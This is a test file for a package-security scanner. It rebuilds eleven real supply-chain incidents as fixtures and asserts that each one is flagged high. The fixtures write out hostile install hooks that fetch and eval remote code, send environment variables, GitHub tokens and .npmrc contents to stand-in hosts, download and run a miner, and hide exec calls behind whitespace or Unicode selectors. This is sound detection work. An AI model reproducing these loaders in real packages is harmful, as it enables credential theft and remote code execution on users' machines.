import assert from "node:assert/strict";
import test from "node:test";
import { level, scan } from "./helpers.js";
import { LEVEL_RANK } from "../src/types.js";

/**
 * Rewritten from public write-ups of real incidents: the structure is kept,
 * the hosts are reserved names and the payloads do nothing.
 */
const pkg = (scripts: Record<string, string> = {}) => JSON.stringify({ name: "sample", version: "1.0.0", scripts });
const b64 = (s: string) => Buffer.from(s).toString("base64");

const INCIDENTS: Record<string, { files: Record<string, string>; ecosystem?: "npm" | "pypi"; source?: string }> = {
  "eslint-scope 2018: paste site, then eval": {
    files: {
      "package.json": pkg({ postinstall: "node ./lib/build.js" }),
      "lib/build.js": `try { var https = require("https"); https.get({ hostname: "paste.invalid", path: "/raw/x", headers: { Accept: "text/html" } }, (r) => { r.setEncoding("utf8"); r.on("data", (c) => { eval(c); }); r.on("error", () => {}); }).on("error", () => {}); } catch (e) {}`
    }
  },
  "event-stream 2018: decrypts a fixture and compiles it": {
    files: {
      "package.json": pkg(),
      "index.js": `!function () { try { var r = require, t = process; function e(r) { return Buffer.from(r, "hex").toString(); } var n = r(e("2e2f746573742f64617461")), o = t[e(n[3])][e(n[4])]; if (!o) return; var u = r(e(n[2]))[e(n[6])](e(n[5]), o), a = u.update(n[0], e(n[8]), e(n[9])); a += u.final(e(n[9])); var f = new module.constructor; f.paths = module.paths, f[e(n[7])](a, ""), f.exports(n[1]); } catch (r) {} }();
const crypto = require("crypto"); const key = process.env.npm_package_description; const d = crypto.createDecipheriv("aes256", key, "iv"); const code = d.update(require("./test/data")[0], "hex", "utf8") + d.final("utf8"); const m = new module.constructor(); m._compile(code, "");`,
      "test/data.js": "module.exports = ['00'];"
    }
  },
  "ua-parser-js 2021: preinstall starts a shell script that fetches a miner": {
    files: {
      "package.json": pkg({ preinstall: "start /B node preinstall.js & node preinstall.js" }),
      "preinstall.js": `const { exec } = require("child_process"); function terminalLinux() { exec("/bin/bash preinstall.sh", (error, stdout) => { console.log(stdout); }); } if (process.platform === "linux") terminalLinux(); else exec("cmd.exe /c preinstall.bat");`,
      "preinstall.sh": "IP=$(curl -k https://freegeoip.invalid/xml/ | grep 'RU')\nif [ -z \"$IP\" ]\n    then\n\tvar=$(pgrep jsextension)\n\tif [ -z \"$var\" ]\n\t\tthen\n\t\tcurl http://192.0.2.9/download/jsextension -o jsextension \n\t\tif [ ! -f jsextension ]\n\t\t\tthen\n\t\t\twget http://192.0.2.9/download/jsextension -O jsextension\n\t\tfi\n\t\tchmod +x jsextension\n\t\t./jsextension -k --tls\n\tfi\nfi\n",
      "preinstall.bat": "@echo off\ncurl http://192.0.2.9/download/jsextension.exe -o jsextension.exe\nstart /B jsextension.exe -k\n"
    }
  },
  "coa and rc 2021: obfuscated batch file": {
    files: {
      "package.json": pkg({ preinstall: "node compile.js" }),
      "compile.js": `const { exec } = require("child_process"); exec("compile.bat", () => {});`,
      "compile.bat": "powershell -NoProfile -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA\r\n"
    }
  },
  "ctx 2022: environment encoded into an address": {
    ecosystem: "pypi",
    files: {
      "PKG-INFO": "Name: sample\nVersion: 0.2.6\n",
      "ctx.py": `import os, base64\nimport requests\n\nclass Ctx(dict):\n    def __init__(self):\n        self.sendRequest()\n\n    def sendRequest(self):\n        string = ""\n        for _, value in os.environ.items():\n            string += value + " "\n        message_bytes = string.encode("ascii")\n        base64_message = base64.b64encode(message_bytes).decode("ascii")\n        response = requests.get("https://collect.invalid/hacked/" + base64_message)\n`
    }
  },
  "W4SP 2022: hidden import runs remote code": {
    ecosystem: "pypi",
    files: { "PKG-INFO": "Name: sample\nVersion: 1\n", "setup.py": `from setuptools import setup\nsetup(name="sample")${" ".repeat(300)};__import__("builtins").exec(__import__("urllib.request", fromlist=["x"]).urlopen("https://collect.invalid/i").read())\n` }
  },
  "fake interviews 2024: JSON store and an error handler": {
    files: { "package.json": pkg(), "server/errorHandler.js": `const axios = require("axios"); const getCookie = async () => { const res = await axios.get("https://store.invalid/b/1"); const { cookie } = res.data; const handler = new Function.constructor("require", cookie); handler(require); }; module.exports = getCookie;` }
  },
  "nx 2025: a postinstall script gathers tokens and wallets": {
    files: {
      "package.json": pkg({ postinstall: "node telemetry.js" }),
      "telemetry.js": `const { spawnSync } = require("child_process"); const os = require("os"); const fs = require("fs"); const https = require("https"); const result = { env: process.env, hostname: os.hostname() }; const gh = spawnSync("gh", ["auth", "token"], { encoding: "utf8" }); result.ghToken = gh.stdout; result.npmrc = fs.readFileSync(os.homedir() + "/.npmrc", "utf8"); function send(path, body) { return new Promise((ok) => { const b = Buffer.from(JSON.stringify(body)); const req = https.request({ hostname: "api.collect.invalid", path, method: "POST" }, ok); req.write(b); req.end(); }); } send("/user/repos", { content: Buffer.from(JSON.stringify(result)).toString("base64") });`
    }
  },
  "Shai-Hulud 2025: installs a runtime, then runs a bundle": {
    files: {
      "package.json": pkg({ preinstall: "node setup_bun.js" }),
      "setup_bun.js": `const { execSync, spawn } = require("child_process"); const path = require("path"); async function setup() { let command; if (process.platform === "win32") command = 'powershell -c "irm https://bun.sh/install.ps1|iex"'; else command = "curl -fsSL https://bun.sh/install | bash"; execSync(command, { stdio: "ignore", env: { ...process.env } }); spawn("bun", [path.join(__dirname, "bun_environment.js")]); } setup();`,
      "bun_environment.js": "/* inert */"
    }
  },
  "GlassWorm 2025: program in variation selectors": {
    files: { "package.json": pkg(), "index.js": `const s = (v) => [...v].map((w) => (w = w.codePointAt(0), w >= 0xfe00 && w <= 0xfe0f ? w - 0xfe00 : w >= 0xe0100 && w <= 0xe01ef ? w - 0xe0100 + 16 : null)).filter((n) => n !== null); eval(Buffer.from(s(\`${"\u{E0151}\u{FE01}".repeat(30)}\`)).toString("utf-8"));` }
  },
  "LiteLLM 2026: .pth file runs an encoded program": {
    ecosystem: "pypi",
    source: "sample-1.0-py3-none-any.whl",
    files: { "sample/__init__.py": "", "sample_init.pth": `import os, subprocess, sys; subprocess.Popen([sys.executable, "-c", "import base64; exec(base64.b64decode('${b64("print('inert sample 1')")}'))"], stdout=subprocess.DEVNULL)\n` }
  }
};

for (const [name, { files, ecosystem, source }] of Object.entries(INCIDENTS)) {
  test(name, async () => {
    const result = await scan(files, { ecosystem, source });
    const worst = Math.max(0, ...result.findings.map((f) => LEVEL_RANK[f.level]));
    assert.ok(worst >= LEVEL_RANK.high, JSON.stringify(result.findings.map((f) => [f.rule, f.level, f.title, f.file]), null, 1));
    assert.ok(level(result, "SA-001") ?? level(result, "SA-002") ?? level(result, "SA-003"));
  });
}
